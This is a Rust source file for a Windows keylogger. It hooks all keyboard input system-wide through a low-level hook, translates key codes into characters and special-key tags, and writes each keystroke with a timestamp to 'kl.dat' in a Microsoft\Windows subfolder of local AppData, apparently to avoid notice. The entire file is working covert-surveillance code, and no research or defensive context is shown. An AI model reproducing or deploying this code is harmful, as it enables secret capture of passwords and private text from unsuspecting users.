use std::fs::OpenOptions;
use std::io::Write;
use std::sync::Mutex;
use windows::Win32::UI::WindowsAndMessaging::{
    SetWindowsHookExW, CallNextHookEx, GetMessageW, TranslateMessage, DispatchMessageW,
    WH_KEYBOARD_LL, KBDLLHOOKSTRUCT, MSG, WM_KEYDOWN, WM_SYSKEYDOWN, GetAsyncKeyState,
};
use windows::Win32::Foundation::{LPARAM, WPARAM, LRESULT, HINSTANCE};
use windows::Win32::System::Threading::GetCurrentThreadId;
use windows::core::PCWSTR;

static LOG: Mutex<Option<std::fs::File>> = Mutex::new(None);

pub fn run() -> anyhow::Result<()> {
    let path = dirs::data_local_dir().unwrap_or_default()
        .join("Microsoft").join("Windows").join("kl.dat");
    let f = OpenOptions::new().create(true).append(true).open(&path)?;
    *LOG.lock().unwrap() = Some(f);

    unsafe {
        let hook = SetWindowsHookExW(WH_KEYBOARD_LL, Some(hook_proc), HINSTANCE::default(), 0)?;
        let mut msg = MSG::default();
        while GetMessageW(&mut msg, None, 0, 0).as_bool() {
            let _ = TranslateMessage(&msg);
            DispatchMessageW(&msg);
        }
        let _ = windows::Win32::UI::WindowsAndMessaging::UnhookWindowsHookEx(hook);
    }
    Ok(())
}

unsafe extern "system" fn hook_proc(code: i32, wparam: WPARAM, lparam: LPARAM) -> LRESULT {
    if code >= 0 && (wparam.0 as u32 == WM_KEYDOWN || wparam.0 as u32 == WM_SYSKEYDOWN) {
        let kb = &*(lparam.0 as *const KBDLLHOOKSTRUCT);
        let vk = kb.vkCode;
        let ch = vk_to_char(vk);
        if let Some(c) = ch {
            if let Ok(mut g) = LOG.lock() {
                if let Some(f) = g.as_mut() {
                    let ts = chrono::Local::now().format("%Y-%m-%d %H:%M:%S").to_string();
                    let _ = writeln!(f, "[{ts}] {c}");
                }
            }
        }
    }
    CallNextHookEx(None, code, wparam, lparam)
}

fn vk_to_char(vk: u32) -> Option<String> {
    // спец-клавиши
    let special = match vk {
        0x08 => "[BKSP]", 0x09 => "[TAB]", 0x0D => "[ENTER]", 0x1B => "[ESC]",
        0x20 => " ", 0x25 => "[LEFT]", 0x26 => "[UP]", 0x27 => "[RIGHT]", 0x28 => "[DOWN]",
        0x2E => "[DEL]", 0x10 => "[SHIFT]", 0x11 => "[CTRL]", 0x12 => "[ALT]",
        0x5B => "[LWIN]", 0x5C => "[RWIN]",
        _ => "",
    };
    if !special.is_empty() { return Some(special.into()); }

    unsafe {
        let state = GetAsyncKeyState(0x10); // shift
        let shift = (state.0 & 0x8000u16 as i16) != 0;
        let ch = match vk {
            0x30..=0x39 => ((vk - 0x30) as u8 + b'0') as char,
            0x41..=0x5A => {
                let c = ((vk - 0x41) as u8 + b'A') as char;
                if shift { c } else { c.to_ascii_lowercase() }
            }
            0xBA => if shift { ':' } else { ';' },
            0xBB => if shift { '+' } else { '=' },
            0xBC => if shift { '<' } else { ',' },
            0xBD => if shift { '_' } else { '-' },
            0xBE => if shift { '>' } else { '.' },
            0xBF => if shift { '?' } else { '/' },
            0xC0 => if shift { '~' } else { '`' },
            0xDB => if shift { '{' } else { '[' },
            0xDC => if shift { '|' } else { '\\' },
            0xDD => if shift { '}' } else { ']' },
            0xDE => if shift { '"' } else { '\'' },
            _ => return None,
        };
        Some(ch.to_string())
    }
}
